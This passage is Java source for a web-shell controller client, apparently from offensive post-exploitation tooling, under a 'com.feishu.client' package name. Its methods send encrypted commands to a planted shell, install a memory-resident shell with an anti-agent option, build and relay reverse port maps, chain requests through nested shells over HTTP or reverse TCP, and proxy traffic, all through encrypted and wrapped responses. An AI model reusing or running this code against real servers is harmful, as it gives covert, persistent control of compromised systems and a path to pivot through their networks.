        params.put("password", Base64.getEncoder().encodeToString(payload));
        params.put("antiAgent", isAntiAgent + "");
        JSONObject result = parseCommonAction("MemShell", params);
        return result;
    }

    /**
     * 创建 createReversePortMap 相关数据或状态。
     *
     * @param listenPort listenPort 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createReversePortMap(String listenPort) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.ACTION_CREATE);
        params.put("listenPort", listenPort);
        JSONObject result = parseCommonAction("ReversePortMap", params);
        return result;
    }

    /**
     * 读取 readReversePortMapData 相关数据或状态。
     *
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject readReversePortMapData(String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "read");
        params.put("socketHash", socketHash);
        JSONObject result = parseCommonAction("ReversePortMap", params);
        return result;
    }

    /**
     * 写入 writeReversePortMapData 相关数据或状态。
     *
     * @param proxyData proxyData 参数
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public boolean writeReversePortMapData(byte[] proxyData, String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "write");
        params.put("socketHash", socketHash);
        params.put("extraData", Base64.getEncoder().encodeToString(proxyData));
        JSONObject result = parseCommonAction("ReversePortMap", params);
        if (result.getString("status").equals("success")) {
            return true;
        }
        return false;
    }

    /**
     * 列出 listReversePortMap 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject listReversePortMap() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.ACTION_LIST);
        JSONObject result = parseCommonAction("ReversePortMap", params);
        return result;
    }

    /**
     * 停止 stopReversePortMap 相关数据或状态。
     *
     * @param listenPort listenPort 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject stopReversePortMap(String listenPort) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "stop");
        params.put("listenPort", listenPort);
        JSONObject result = parseCommonAction("ReversePortMap", params);
        return result;
    }

    /**
     * 关闭 closeReversePortMap 相关数据或状态。
     *
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject closeReversePortMap(String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "close");
        params.put("socketHash", socketHash);
        JSONObject result = parseCommonAction("ReversePortMap", params);
        return result;
    }

    /**
     * 处理 warpTransferPayload 业务逻辑。
     *
     * @param payloadBody payloadBody 参数
     * @param scriptType scriptType 参数
     * @param target target 参数
     * @param type type 参数
     * @param direction direction 参数
     * @param effectHeaders effectHeaders 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public byte[] warpTransferPayload(byte[] payloadBody, String scriptType, String target, String type, String direction, String effectHeaders) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("target", target);
        params.put("type", type);
        params.put("direction", direction);
        params.put("effectHeaders", effectHeaders);
        params.put("payloadBody", Base64.getEncoder().encodeToString(payloadBody));
        byte[] data = Utils.getData(this.cryptor, "Transfer", params, scriptType);
        return data;
    }

    /**
     * 处理 transferPayload 业务逻辑。
     *
     * @param payloadBody payloadBody 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public Map<String, Object> transferPayload(byte[] payloadBody) throws Exception {
        Map<String, Object> resultObj = Utils.requestAndParse(this.currentUrl, this.currentHeaders, payloadBody, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
        return resultObj;
    }

    /**
     * 处理 doRequestAndParse 业务逻辑。
     *
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private Map<String, Object> doRequestAndParse(byte[] data) throws Exception {
        if (this.needTransfer) {
            for (int i = this.childList.size() - 1; i >= 0; i--) {
                String scriptType = this.shellChains.get(i).getString("type");
                Map<String, Object> childObj = this.childList.get(i);
                JSONObject childShellEntity = (JSONObject) childObj.get("childShellEntity");
                String childScriptType = childShellEntity.getString("type");
                Map<String, String> childHeaders = this.scriptHeaders.get(childScriptType);
                StringBuilder childHeadersStr = new StringBuilder();
                if (childHeaders != null) {
                    for (String headerName : childHeaders.keySet()) {
                        childHeadersStr.append(String.format("%s|%s\n", headerName, childHeaders.get(headerName)));
                    }
                }
                BShell bShell = (BShell) childObj.get("bShell");
                String target = childShellEntity.getString("url");
                int bShellType = bShell.getType();
                String transMode = "HTTP";
                String direction = "Forward";
                if (bShellType == Constants.BSHELL_TYPE_TCP) {
                    transMode = "TCP";
                } else if (bShellType == Constants.BSHELL_TYPE_HTTP) {
                    transMode = "HTTP";
                } else if (bShellType == Constants.BSHELL_TYPE_TCP_REVERSE) {
                    transMode = "TCP";
                    direction = "Reverse";
                }
                data = warpTransferPayload(data, scriptType, target, transMode, direction, childHeadersStr.toString());
            }
            return transferPayload(data);
        }
        return Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
    }

    /**
     * 处理 doProxy 业务逻辑。
     *
     * @param type type 参数
     * @param target target 参数
     * @param payloadBody payloadBody 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject doProxy(String type, String target, String payloadBody) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("type", type);
        params.put("target", target);
        params.put("payloadBody", payloadBody);
        JSONObject result = parseCommonAction("Proxy", params);
        return result;
    }

    /**
     * 解析 parseCommonAction 相关数据或状态。
     *
     * @param payloadName payloadName 参数
     * @param params params 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private JSONObject parseCommonAction(String payloadName, Map<String, String> params) throws Exception {
        String resultTxt;
        if (this.effectType.equals("aspx")) {
            params.put("sessionId", this.sessionId);
        }
        byte[] data = Utils.getData(this.cryptor, payloadName, params, this.effectType);
        Map<String, Object> resultObj = doRequestAndParse(data);
        byte[] resData = extractPayload((byte[]) resultObj.get("data"), this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
        if (this.effectType.equals("native")) {
            resultTxt = new String(this.cryptor.decryptCompatible(resData));
        } else {
            try {
                resultTxt = new String(this.cryptor.decrypt(resData));
            } catch (InvocationTargetException e) {
                this.compareMode = Constants.COMPARE_MODE_BYTES;
                resultTxt = new String(this.cryptor.decrypt(extractPayload((byte[]) resultObj.get("data"), this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes)));
            }
        }
        JSONObject result = new JSONObject(resultTxt);
        for (String key : result.keySet()) {
            result.put(key, new String(Base64.getDecoder().decode(result.getString(key)), "UTF-8"));
        }
        return result;
    }

    @Override // com.feishu.client.core.IShellService
    public void setCompareMode(int compareMode) {
        this.compareMode = compareMode;
    }

    /**
     * 处理 extractPayload 业务逻辑。
     *
     * @param resData resData 参数
     * @param compareMode compareMode 参数
     * @param beginIndex beginIndex 参数
     * @param endIndex endIndex 参数
     * @param prefixBytes prefixBytes 参数
     * @param suffixBytes suffixBytes 参数
     * @return 处理后的结果数据
     */
    private static byte[] extractPayload(byte[] resData, int compareMode, int beginIndex, int endIndex, byte[] prefixBytes, byte[] suffixBytes) {
        if (compareMode == Constants.COMPARE_MODE_NUM) {
            if (resData.length - endIndex >= beginIndex) {
                resData = Arrays.copyOfRange(resData, beginIndex, resData.length - endIndex);
            }
        } else if (compareMode == Constants.COMPARE_MODE_BYTES) {
            int beginIndex2 = Utils.indexOf(resData, prefixBytes) + prefixBytes.length;
            int endIndex2 = resData.length - Utils.indexOf(resData, suffixBytes);
            if (resData.length - endIndex2 >= beginIndex2) {
                resData = Arrays.copyOfRange(resData, beginIndex2, resData.length - endIndex2);
            }
        }
        return resData;
    }
}
